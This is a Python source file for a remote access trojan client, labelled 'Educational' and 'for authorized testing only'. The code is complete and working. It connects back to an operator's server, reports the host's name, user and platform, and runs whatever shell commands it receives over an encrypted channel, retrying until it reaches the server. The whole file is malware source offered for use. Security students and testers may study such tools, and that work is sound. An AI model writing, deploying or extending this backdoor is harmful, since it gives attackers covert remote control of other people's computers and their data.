# rat_client.py
import socket
import threading
import json
import base64
import os
import subprocess
import sys
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

class EducationalRATClient:
    def __init__(self, host, port, encryption_key):
        self.host = host
        self.port = port
        self.encryption_key = encryption_key
        self.connection = None
        self.cipher = None
        self.running = True
        
        # Initialize encryption
        self._setup_encryption()
        
    def _setup_encryption(self):
        """Set up encryption using the provided key"""
        try:
            # Derive a proper Fernet key from the input
            kdf = PBKDF2HMAC(
                algorithm=hashes.SHA256(),
                length=32,
                salt=b'rat_salt_123',  # Fixed salt for demo purposes
                iterations=100000,
            )
            key = base64.urlsafe_b64encode(kdf.derive(self.encryption_key.encode()))
            self.cipher = Fernet(key)
        except Exception as e:
            print(f"Encryption setup failed: {e}")
            self.cipher = None
    
    def encrypt_data(self, data):
        """Encrypt data before sending"""
        if self.cipher:
            try:
                if isinstance(data, str):
                    data = data.encode()
                encrypted = self.cipher.encrypt(data)
                return base64.b64encode(encrypted).decode()
            except Exception as e:
                print(f"Encryption error: {e}")
        return data
    
    def decrypt_data(self, encrypted_data):
        """Decrypt received data"""
        if self.cipher:
            try:
                if isinstance(encrypted_data, str):
                    encrypted_data = encrypted_data.encode()
                decrypted = base64.b64decode(encrypted_data)
                return self.cipher.decrypt(decrypted).decode()
            except Exception as e:
                print(f"Decryption error: {e}")
        return encrypted_data
    
    def connect_to_server(self):
        """Establish connection to the server"""
        try:
            self.connection = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.connection.connect((self.host, self.port))
            print(f"Connected to {self.host}:{self.port}")
            return True
        except Exception as e:
            print(f"Connection failed: {e}")
            return False
    
    def reliable_send(self, data):
        """Send data reliably with JSON encoding and encryption"""
        try:
            # Encrypt the data before sending
            encrypted_data = self.encrypt_data(data)
            json_data = json.dumps({'data': encrypted_data})
            self.connection.send(json_data.encode())
        except Exception as e:
            print(f"Send error: {e}")
    
    def reliable_receive(self):
        """Receive data reliably with JSON decoding and decryption"""
        json_data = ""
        while True:
            try:
                chunk = self.connection.recv(1024).decode()
                if not chunk:
                    return None
                json_data += chunk
                parsed_data = json.loads(json_data)
                encrypted_data = parsed_data['data']
                # Decrypt the received data
                decrypted_data = self.decrypt_data(encrypted_data)
                return decrypted_data
            except json.JSONDecodeError:
                continue
            except Exception as e:
                print(f"Receive error: {e}")
                return None
    
    def execute_command(self, command):
        """Execute system command"""
        try:
            if command.lower().startswith('cd '):
                # Handle directory change
                new_dir = command[3:].strip()
                try:
                    os.chdir(new_dir)
                    return f"Changed directory to: {os.getcwd()}"
                except Exception as e:
                    return f"Directory change failed: {e}"
            else:
                # Execute other commands
                result = subprocess.check_output(
                    command, 
                    shell=True, 
                    stderr=subprocess.STDOUT,
                    stdin=subprocess.DEVNULL
                )
                return result.decode('utf-8', errors='ignore')
        except subprocess.CalledProcessError as e:
            return f"Command failed with return code {e.returncode}: {e.output.decode('utf-8', errors='ignore')}"
        except Exception as e:
            return f"Command execution error: {str(e)}"
    
    def send_system_info(self):
        """Send system information to server"""
        try:
            system_info = {
                'hostname': os.environ.get('COMPUTERNAME') or os.uname().nodename,
                'username': os.environ.get('USERNAME') or os.environ.get('USER'),
                'platform': sys.platform,
                'current_dir': os.getcwd()
            }
            self.reliable_send(json.dumps({'type': 'system_info', 'data': system_info}))
        except Exception as e:
            print(f"Error sending system info: {e}")
    
    def run(self):
        """Main client loop"""
        print("Educational RAT Client - For authorized testing only")
        
        while self.running:
            try:
                if not self.connection:
                    if not self.connect_to_server():
                        print("Retrying connection in 5 seconds...")
                        threading.Event().wait(5)
                        continue
                
                # Send system information upon connection
                self.send_system_info()
                
                # Main command loop
                while self.running:
                    # Receive command from server
                    command = self.reliable_receive()
                    if command is None:
                        print("Connection lost")
                        self.connection = None
                        break
                    
                    if command.lower() in ['quit', 'exit', 'disconnect']:
                        print("Received disconnect command")
                        self.running = False
                        break
                    
                    if command.lower() == 'heartbeat':
                        # Respond to heartbeat check
                        self.reliable_send("alive")
                        continue
                    
                    # Execute command and send result
                    print(f"Executing command: {command}")
                    result = self.execute_command(command)
                    self.reliable_send(result)
                    
            except Exception as e:
                print(f"Error in main loop: {e}")
                self.connection = None
                threading.Event().wait(5)

def main():
    if len(sys.argv) != 4:
        print("Usage: python rat_client.py <encryption_key> <server_ip> <server_port>")
        print("Example: python rat_client.py mysecretkey 127.0.0.1 4444")
        sys.exit(1)
    
    try:
        ENCRYPTION_KEY = sys.argv[1]
        SERVER_HOST = sys.argv[2]
        SERVER_PORT = int(sys.argv[3])
        
        client = EducationalRATClient(SERVER_HOST, SERVER_PORT, ENCRYPTION_KEY)
        client.run()
        
    except ValueError:
        print("Error: Port must be a valid integer")
    except Exception as e:
        print(f"Error: {e}")

if __name__ == "__main__":
    main()